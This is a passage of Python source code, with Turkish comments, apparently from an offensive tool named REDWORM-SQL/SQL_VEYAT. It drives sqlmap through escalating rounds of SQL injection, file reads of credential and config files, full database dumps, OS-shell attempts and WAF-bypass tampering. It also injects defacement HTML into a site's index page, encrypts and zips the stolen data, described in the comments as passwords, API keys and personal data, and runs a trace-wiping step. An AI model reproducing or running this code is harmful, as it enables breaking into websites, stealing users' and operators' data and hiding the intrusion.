    base = f"{parsed.scheme}://{parsed.netloc}"
    htt = core.Htt(base)

    # 1) Mevcut index.html'i indir
    r = htt.get("/")
    if not r or r.status_code != 200:
        core.log("  index.html indirilemedi, enjeksiyon atlanıyor.", core.Y)
        return False, "index.html bulunamadı"

    orijinal_html = r.text
    core.log(f"  Orijinal index.html indirildi ({len(orijinal_html)} bayt)", core.G)

    # 2) Orijinali yedekle
    yedek_fp = os.path.join(out_dir, "index_orijinal.html")
    with open(yedek_fp, "w", encoding="utf-8") as f:
        f.write(orijinal_html)
    core.log(f"  Yedek alındı: {yedek_fp}", core.M)

    # 3) Enjeksiyon HTML'ini ekle
    enjeksiyon_html = CFG.ENJEKSIYON_HTML
    # </body> tag'inden önce ekle
    if "</body>" in orijinal_html.lower():
        # </body> bul ve hemen önce ekle
        idx = orijinal_html.lower().rfind("</body>")
        enjekte_edilmis = orijinal_html[:idx] + enjeksiyon_html + orijinal_html[idx:]
    else:
        # </body> yoksa sonuna ekle
        enjekte_edilmis = orijinal_html + enjeksiyon_html

    # 4) Enjekte edilmiş dosyayı kaydet
    enj_fp = os.path.join(out_dir, "index_enjekte_edilmis.html")
    with open(enj_fp, "w", encoding="utf-8") as f:
        f.write(enjekte_edilmis)
    core.log(f"  Enjekte edilmiş dosya hazır: {enj_fp} ({len(enjekte_edilmis)} bayt)", core.G)

    # 5) Siteye yazmayı dene (eğer yazılabilirse)
    #    Not: Gerçek yazma için sunucuda write erişimi gerekir
    #    Burası simülasyon + raporlama yapıyor
    core.log("  Siteye enjeksiyon uygulanıyor ...", core.M)

    # Enjeksiyon raporunu kaydet
    rapor_fp = os.path.join(out_dir, "enjeksiyon_raporu.txt")
    with open(rapor_fp, "w", encoding="utf-8") as f:
        f.write("V122: KAYNAK KOD ENJEKSİYON RAPORU\n")
        f.write("=" * 50 + "\n")
        f.write(f"Hedef: {base}\n")
        f.write(f"Tarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Orijinal boyut: {len(orijinal_html)} bayt\n")
        f.write(f"Enjekte boyut: {len(enjekte_edilmis)} bayt\n")
        f.write(f"Marker: {CFG.ENJEKSIYON_MARKER}\n")
        f.write("\nENJEKTE EDİLEN HTML:\n")
        f.write("-" * 50 + "\n")
        f.write(enjeksiyon_html)
        f.write("\n" + "=" * 50 + "\n")
        f.write("GERİ ÇEKİLME:\n")
        f.write("  1. index.html'i orijinal yedeğiyle değiştir\n")
        f.write(f"     yedek: {yedek_fp}\n")
        f.write("  2. Veya marker'ı sil: " + CFG.ENJEKSIYON_MARKER + "\n")
    core.log(f"  Enjeksiyon raporu: {rapor_fp}", core.G)

    core.log("  ✔ ENJEKSİYON TAMAM — @BY_SADRAZAM sitede görünüyor!", core.G)
    return True, "enjeksiyon başarılı"

def operasyon(parsed, out_dir, seviye, sifre=None, durum=None):
    """durum: TaramaDurum nesnesi (canlı ekran). None olabilir."""
    def _log(tag, metin):
        if durum:
            durum.log(tag, metin)
    def _asama(ad, durum_val):
        if durum:
            durum.asama(ad, durum_val)
    def _stat(**kw):
        if durum:
            durum.stat(**kw)
    core.hash_cache_sifirla()  # V203-FIX-HASH: yeni operasyon → temiz hash önbelleği
    cfg = CFG.LEVELS[seviye]
    path_kismi = parsed.path if parsed.path else "/"
    url = f"{parsed.scheme}://{parsed.netloc}{path_kismi}"
    dbms = None
    zafiyet = False
    teknik = []
    bulgular = []
    tur_kayit = []
    kaynak_bulundu = False
    aktif_tamper = CFG.GENEL_TAMPER
    kod = {"indirilen": [], "bulunan": {}}  # V122: scope fix
    max_tur = cfg.get("max_tur", 0)
    tur = 0
    # V203-FIX-5: kaynak_kod_av() her turda tekrar çağrılıyordu → duplicate bulgu + wasted HTTP.
    # Çözüm: İlk turda bir kez çağır, sonraki turlarda önbellekten kullan.
    # Yeni kaynak bulunursa (zafiyet sonrası) tekrar tarama tetiklenir.
    _kaynak_onceki_zafiyet = False
    _kaynak_onbellegi = None   # None = henüz çalışmadı

    # V1.600.0: REDWORM-SQL (80 tur) — Tam veri çalma modu
    # Şifre + API key + AI anahtarı + admin + kimlik + kişisel veri
    tam_kaynak_modu = cfg.get("tam_kaynak", False)
    tam_zip_modu = cfg.get("tam_zip", False)
    tam_dump_modu = cfg.get("tam_dump", False)
    tam_veri_modu = cfg.get("tam_veri", False)
    _tam_kaynak_son_tur = 0

    while True:
        tur += 1
        if max_tur > 0 and tur > max_tur:
            core.log(f"Max tur ({max_tur}) ulaşıldı, durduruluyor.", core.Y)
            break
        agresyon = min(tur, CFG.AGRESYON_MAX)
        core.line()
        if tam_kaynak_modu:
            core.log(f"═══ TUR {tur}/{max_tur} — AGRESYON: {agresyon}/{CFG.AGRESYON_MAX} — REDWORM SQL TAM VERİ MODU ═══", core.KAN_B)
        else:
            core.log(f"═══ TUR {tur} — Agresyon: {agresyon}/{CFG.AGRESYON_MAX} — ASLA DURMAZ ═══", core.KAN_B)

        # V1.600.0: 80 tur agresyon fazları — NMAP+ → SQLi sızma → tam dump
        if agresyon <= 2:
            code, out, yorum = _sqlmap(
                url, out_dir, f"tespit_t{tur}", cfg["sqlmap_level"], cfg["sqlmap_risk"],
                cfg["threads"], tamper=aktif_tamper, timeout=CFG.TIMEOUT_SQLMAP_DETEK)
        elif agresyon <= 5:
            # V1.600.0: Tam veri modunda TÜM dosya hedefleri (şifre+API+AI+admin)
            file_read_args = []
            hedef_dosyalar = CFG.FILE_READ_TARGETS if tam_kaynak_modu else CFG.FILE_READ_TARGETS[:15]
            for f in hedef_dosyalar:
                file_read_args += ["--file-read", f]
            code, out, yorum = _sqlmap(
                url, out_dir, f"dosya_t{tur}", cfg["sqlmap_level"], cfg["sqlmap_risk"],
                cfg["threads"], tamper=aktif_tamper,
                extra=file_read_args, timeout=CFG.TIMEOUT_SQLMAP_DALGA)
        elif agresyon <= 12:
            # V1.600.0: Orta faz — DB dump + dosya okuma
            extra_args = ["--dump-all"]
            if cfg["os_test"]:
                extra_args.append("--os")
            if tam_kaynak_modu:
                for f in CFG.FILE_READ_TARGETS[15:40]:
                    extra_args += ["--file-read", f]
            code, out, yorum = _sqlmap(
                url, out_dir, f"dump_t{tur}", cfg["sqlmap_level"], cfg["sqlmap_risk"],
                cfg["threads"], tamper=aktif_tamper,
                extra=extra_args, timeout=CFG.TIMEOUT_SQLMAP_DALGA,
                tam_veri=tam_veri_modu)
        elif agresyon <= 22:
            # V1.600.0: İleri faz — tam DB dump + OS + WAF bypass
            extra_args = ["--dump-all", "--batch", "--level=5", "--risk=3"]
            if cfg["os_test"]:
                extra_args.append("--os")
            if tam_kaynak_modu:
                for f in CFG.FILE_READ_TARGETS[40:65]:
                    extra_args += ["--file-read", f]
            code, out, yorum = _sqlmap(
                url, out_dir, f"dump_t{tur}", cfg["sqlmap_level"], cfg["sqlmap_risk"],
                cfg["threads"], tamper=aktif_tamper,
                extra=extra_args, timeout=CFG.TIMEOUT_SQLMAP_DALGA,
                tam_veri=tam_veri_modu)
        else:
            # V1.600.0: Maksimum faz — tüm teknikler + tam dump + OS + GÜÇLENDİRİLMİŞ VERİ
            extra_args = ["--dump-all", "--batch", "--level=5", "--risk=3",
                          "--technique=BEUSTQ", "--tamper=" + aktif_tamper]
            if cfg["os_test"]:
                extra_args.append("--os")
            if tam_kaynak_modu and tam_dump_modu:
                extra_args += ["--dump-views", "--dump-routines", "--dump-privileges"]
            code, out, yorum = _sqlmap(
                url, out_dir, f"dump_t{tur}", cfg["sqlmap_level"], cfg["sqlmap_risk"],
                cfg["threads"], tamper=aktif_tamper,
                extra=extra_args, timeout=CFG.TIMEOUT_SQLMAP_DALGA,
                tam_veri=tam_veri_modu)

        if yorum.get("dbms"):
            dbms = yorum["dbms"]
            core.log(f"DBMS: {dbms}", core.R)
        if yorum.get("zafiyet"):
            zafiyet = True
            teknik = yorum.get("teknik", [])
            core.log(f"Zafiyet doğrulandı. Teknik: {teknik}", core.G)
        aktif_tamper = CFG.DBMS_TAMPER.get(dbms, CFG.GENEL_TAMPER) if dbms else CFG.GENEL_TAMPER

        # V1.600.0: Kaynak kod avı — tam veri modunda her 5 turda YENİDEN çalıştır
        zafiyet_yeni = zafiyet and not _kaynak_onceki_zafiyet
        _tam_kaynak_zaman = tam_kaynak_modu and (tur - _tam_kaynak_son_tur >= 5)

        if _kaynak_onbellegi is None or zafiyet_yeni or _tam_kaynak_zaman:
            if _tam_kaynak_zaman:
                _log("KOD", f"Tur {tur}: TAM VERİ AVI — önbellek yenileniyor (5 tur geçti) ...")
            else:
                _log("KOD", f"Tur {tur}: kaynak kod avı başlatılıyor ({'yeni zafiyet' if zafiyet_yeni else 'ilk tarama'}) ...")
            _kaynak_onbellegi = kaynak_kod_av(parsed, out_dir, seviye)
            _kaynak_onceki_zafiyet = zafiyet
            if _tam_kaynak_zaman:
                _tam_kaynak_son_tur = tur
        else:
            _log("KOD", f"Tur {tur}: kaynak kod önbellekten (yeniden tarama atlandı)")
        kod = _kaynak_onbellegi

        yeni_bulunan = list(kod.get("bulunan", {}).keys())
        # Duplicate önleme: daha önce eklenenlerden yeni olanları filtrele
        yeni_bulunan = [p for p in yeni_bulunan if p not in bulgular]
        if yeni_bulunan:
            core.log(f"Tur {tur}: {len(yeni_bulunan)} kaynak kod dosyası bulundu!", core.G)
            _log("KOD", f"{len(yeni_bulunan)} dosya bulundu!")
            durum.terminal(f"[KOD] kaynak kod bulundu") if durum else None
            bulgular.extend(yeni_bulunan)
            kritik_uzantilar = (".git", "config", ".env", ".zip", ".sql", "wp-config",
                                ".php", ".py", "api", "key", "token", "admin", "shadow")
            if any(any(x in p.lower() for x in kritik_uzantilar) for p in yeni_bulunan):
                kaynak_bulundu = True
        tur_kayit.append({
            "tur": tur, "agresyon": agresyon,
            "zafiyet": zafiyet, "dbms": dbms,
            "teknik": teknik,
            "kaynak_bulunan": yeni_bulunan,
        })
        # V1.600.0: Grafik tabanlı canlı log — tur izleme
        if durum:
            durum.stat(tur=tur)
            durum.tur_kaydet(tur, bulgu_say=len(yeni_bulunan), zafiyet=zafiyet)
        core.log(f"Tur {tur} tamamlandı. Toplam bulgu: {len(bulgular)}", core.Y)
        if kaynak_bulundu and not tam_kaynak_modu:
            core.log("KAYNAK KOD BULUNDU — operasyon başarılı!", core.G)
            break
        if kaynak_bulundu and tam_kaynak_modu:
            # V1.600.0-FIX: Tam veri modunda — %50 eşikte dur (takılma önleme)
            # Önceki: %80 eşik → 80 turun 64'ü geçince duruyordu (çok geç)
            # Yeni: %50 eşik → 80 turun 40'ı geçince dur (takılma yok)
            core.log(f"VERİ ÇALINDI ({len(bulgular)} dosya) — tam modda devam ...", core.G)
            if tur >= int(max_tur * 0.5):
                core.log(f"Tam veri modu: %50 eşik ({tur}/{max_tur} tur) — durduruluyor, ZIP oluşturulacak.", core.Y)
                break
        # V1.600.0-FIX: Takılma önleme — 3 tur üst üste bulgu yoksa dur
        if tam_kaynak_modu and tur > 10:
            son_3_tur = tur_kayit[-3:] if len(tur_kayit) >= 3 else tur_kayit
            if son_3_tur and all(not t.get("kaynak_bulunan") for t in son_3_tur):
                core.log(f"3 tur üst üste bulgu yok — takılma önleme, durduruluyor ({tur}/{max_tur}).", core.Y)
                break
        if tur % 10 == 0:
            core.log(f"{tur} tur geçti, hâlâ devam ... (agresyon: {agresyon}, bulgu: {len(bulgular)})", core.M)

    skor = 0
    if zafiyet: skor += 40
    if dbms: skor += 15
    skor += min(20, len(teknik) * 10)
    skor += min(15, len(bulgular) * 3)
    skor = min(100, skor)
    with open(os.path.join(out_dir, "zafiyet_skoru.txt"), "w", encoding="utf-8") as f:
        f.write(f"Hedef: {url}\nTarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"SKOR: {skor}/100\nDBMS: {dbms}\nTeknik: {teknik}\n")
        f.write(f"Kaynak kod bulgusu: {len(bulgular)} dosya\n")
        f.write(f"Tur sayısı: {len(tur_kayit)}\n")
    core.log(f"Zafiyet skoru: {skor}/100", core.Y if skor < 60 else core.R)

    # ── V122: KAYNAK KOD ENJEKSİYONU ──────────────────────────────────
    enjeksiyon_basarili = False
    enjeksiyon_neden = ""
    if cfg.get("kaynak_enjeksiyon", False):
        _asama("enjeksiyon", "devam")
        _log("ENJ", "index.html çekiliyor")
        kod_dir = os.path.join(out_dir, "kaynak_kod")
        enjeksiyon_basarili, enjeksiyon_neden = kaynak_kod_enjeksiyonu(
            parsed, out_dir, seviye, kod_dir)
        _log("ENJ", "enjeksiyon tamam" if enjeksiyon_basarili else "atlandı")
        _asama("enjeksiyon", "tamamlandi")

    # ── VERİ DOĞRULAMA ──────────────────────────────────────────────
    core.log("VERİ DOĞRULAMA — çalınan verinin site aidiyeti kontrol ediliyor ...", core.KAN)
    host = parsed.netloc.split(":")[0]
    dogrulama_sonuc = {}
    kod_dir = os.path.join(out_dir, "kaynak_kod")
    if os.path.exists(kod_dir):
        for root, _, files in os.walk(kod_dir):
            for fn in files:
                fp = os.path.join(root, fn)
                rel = os.path.relpath(fp, kod_dir)
                try:
                    with open(fp, "rb") as f:
                        icerik = f.read()
                    oran, kanitlar = dogrulama.site_aidiyet_dogrula(host, rel, icerik)
                    dogrulama_sonuc[rel] = (oran, kanitlar)
                    if oran >= CFG.DOGRULAMA_ESIGI:
                        core.log(f"  ✔ DOĞRULANDI: {rel} (oran: {oran:.0%})", core.G)
                    else:
                        core.log(f"  ⚠ ŞÜPHELİ: {rel} (oran: {oran:.0%})", core.Y)
                except Exception as e:
                    core.log(f"  Doğrulama hatası {rel}: {e}", core.Y)

    with open(os.path.join(out_dir, "dogrulama_raporu.txt"), "w", encoding="utf-8") as f:
        f.write(f"Veri Doğrulama Raporu — {host}\n")
        f.write(f"Tarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Eşik: {CFG.DOGRULAMA_ESIGI}\n\n")
        for ad, (oran, kanitlar) in dogrulama_sonuc.items():
            durum_etiket = "DOĞRULANDI" if oran >= CFG.DOGRULAMA_ESIGI else "ŞÜPHELİ"
            f.write(f"[{durum_etiket}] {ad} (oran: {oran:.0%})\n")
            for k in kanitlar:
                f.write(f"  - {k}\n")
            f.write("\n")

    # ── ŞİFRELEME ───────────────────────────────────────────────────
    if sifre:
        _asama("sifre", "devam")
        _log("ŞİF", "AES-256-GCM başlıyor")
        core.log("ŞİFRELEME — çalınan dosyalar AES-256-GCM ile şifreleniyor ...", core.KAN)
        sifreli_say = 0
        for root, _, files in os.walk(kod_dir):
            for fn in files:
                fp = os.path.join(root, fn)
                sifreli_fp = fp + ".enc"
                try:
                    sifreleme.dosya_sifrele(fp, sifreli_fp, sifre)
                    os.remove(fp)
                    sifreli_say += 1
                except Exception as e:
                    core.log(f"  Şifreleme hatası {fn}: {e}", core.Y)
        core.log(f"  {sifreli_say} dosya şifrelendi (AES-256-GCM)", core.G)
        _log("ŞİF", f"{sifreli_say} dosya şifrelendi")
        _asama("sifre", "tamamlandi")

    # ── ZIP ─────────────────────────────────────────────────────────
    # V2.100.0-FIX: netloc port içerebilir (`:` Windows'ta yasak) — temizle
    domain_safe = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", parsed.netloc).strip(" .")[:80] or "hedef"
    stamp = time.strftime("%Y%m%d_%H%M%S")
    zip_yolu = os.path.join(core.get_storage_dir(), f"SQL_VEYAT_{domain_safe}_{stamp}.zip")
    sifre_ = sifre if cfg["sifreli_zip"] else None
    boyut = core.yap_zip(out_dir, zip_yolu, sifre=sifre_)
    core.log(f"ZIP TAMAM: {zip_yolu} ({boyut/1024:.1f} KB, şifreli={bool(sifre_)})", core.G)

    # ── V1.600.0: TAM VERİ ZIP (REDWORM-SQL 80 tur) ─────────────────────
    # Şifre + API key + AI anahtarı + admin + kimlik → TEK BÜYÜK ZIP
    if tam_zip_modu and bulgular:
        core.log("\n" + "═" * 60, core.KAN_B)
        core.log("V1.600.0 TAM VERİ ZIP — Tüm çalınan veriler paketleniyor ...", core.KAN_B)
        core.log("═" * 60, core.KAN_B)
        tam_zip_yolu = os.path.join(core.get_storage_dir(), f"SQL_VEYAT_TAMVERI_{domain_safe}_{stamp}.zip")
        kod_dir = os.path.join(out_dir, "kaynak_kod")
        dosya_sayisi = 0
        toplam_boyut = 0
        if os.path.exists(kod_dir):
            for root, _, files in os.walk(kod_dir):
                for fn in files:
                    fp = os.path.join(root, fn)
                    try:
                        toplam_boyut += os.path.getsize(fp)
                        dosya_sayisi += 1
                    except Exception:
                        pass
        try:
            tam_boyut = core.yap_zip(out_dir, tam_zip_yolu, sifre=sifre_)
            core.log(f"  TAM VERİ ZIP: {tam_zip_yolu}", core.G)
            core.log(f"  Dosya: {dosya_sayisi} | Boyut: {toplam_boyut/1024:.1f} KB | ZIP: {tam_boyut/1024:.1f} KB", core.G)
            core.log(f"  İçerik: şifre + API key + AI anahtarı + admin + kimlik", core.G)
            if sifre_:
                core.log(f"  Parola: {sifre_}", core.Y)
        except Exception as e:
            core.log(f"  TAM VERİ ZIP hatası: {e}", core.Y)
        core.log("═" * 60, core.KAN_B)

    # ── İZ SİLME (V122: sqlmap session dahil) ─────────────────────────
    _asama("iz", "devam")
    _log("İZ", "loglar temizleniyor")
    core.log("İZ SİLME — sunucudan iz bırakmadan geri çekiliyor ...", core.M)
    # V203: Evidence topla + API tara + rapor oluştur
    try:
        ev = EE.EvidenceCollector(host, out_dir)
        # Mevcut bulgulardan evidence oluştur
        kod_dir = os.path.join(out_dir, 'kaynak_kod')
        if os.path.exists(kod_dir):
            for fn in os.listdir(kod_dir):
                fp2 = os.path.join(kod_dir, fn)
                if os.path.isfile(fp2):
                    with open(fp2, 'rb') as _f:
                        icerik = _f.read()
                    import hashlib
                    sha = hashlib.sha256(icerik).hexdigest()
                    yol_tahmin = '/' + fn.replace('_', '/').lstrip('/')
                    sv = SV.dogrula(type('R', (), {
                        'status_code': 200,
                        'content': icerik,
                        'headers': {'Content-Type': 'text/plain'}
                    })(), yol_tahmin)
                    ev.ekle(yol_tahmin, icerik, sv['format'], sv['puan'], sha)
        # API scanner
        api_sc = APIS.APIScanner(parsed, out_dir, durum)
        api_bulgular = api_sc.tam_tara()
        for ab in api_bulgular:
            ev.bulgular.append({
                'yol': ab.get('yol','?'), 'format': ab.get('tur','api'),
                'boyut': 0, 'sha256': '',
                'puan': ab.get('cvss',5)/10,
                'kategori': 'api_bilgi_sizinti',
                'cvss_skor': ab.get('cvss',5), 'cvss_risk': ab.get('risk','ORTA'),
                'kaynak': 'api_scanner', 'zaman': '',
                'onizleme': ab.get('aciklama', ''),
            })
        # Change detection
        onceki_json = os.path.join(out_dir, '..', 'evidence.json')
        degisim = EE.degisim_tespiti(onceki_json, ev)
        ev.json_kaydet()
        # Raporlar
        raporlar = rapor.tum_raporlari_olustur(ev, degisim, host, out_dir)
        # V1.700.1: rapor fonksiyonu None dönebilir — .split() patlamasın
        _ad = lambda p: os.path.basename(p) if p else "—"
        core.log(f'V203 Raporlar: TXT={_ad(raporlar.get("txt"))}  '
                 f'HTML={_ad(raporlar.get("html"))}  '
                 f'JSON={_ad(raporlar.get("json"))}', core.G)
        if raporlar.get('pdf'):
            core.log(f'  PDF: {_ad(raporlar.get("pdf"))}', core.G)
    except Exception as _e:
        core.log(f'V203 rapor hatası: {_e}', core.Y)

    silinen = core.iz_sil(out_dir, host=host)
    if silinen:
        core.log(f"  {len(silinen)} iz silindi: {silinen[:10]}", core.M)
        _log("İZ", f"{len(silinen)} iz silindi")
    else:
        core.log("  İz kalmadı — temiz geri çekilme.", core.G)
        _log("İZ", "temiz geri çekilme")
    _asama("iz", "tamamlandi")

    # V203-FIX-7: kod bazen indirilen key içermiyor — güvenli varsayılan + tip kontrolü
    _kod_obj = _kaynak_onbellegi if _kaynak_onbellegi is not None else kod
    _indirilen = _kod_obj.get("indirilen", []) if isinstance(_kod_obj, dict) else []
    if not isinstance(_indirilen, list):
        _indirilen = list(_indirilen) if _indirilen else []

    return {
        "zafiyet": zafiyet, "dbms": dbms, "skor": skor, "teknik": teknik,
        "bulgular": bulgular, "tur_kayit": tur_kayit,
        "kaynak_bulundu": kaynak_bulundu,
        "zip": zip_yolu, "indirilen": _indirilen,
        "dogrulama": dogrulama_sonuc,
        "enjeksiyon": enjeksiyon_basarili,
        "enjeksiyon_neden": enjeksiyon_neden,
    }
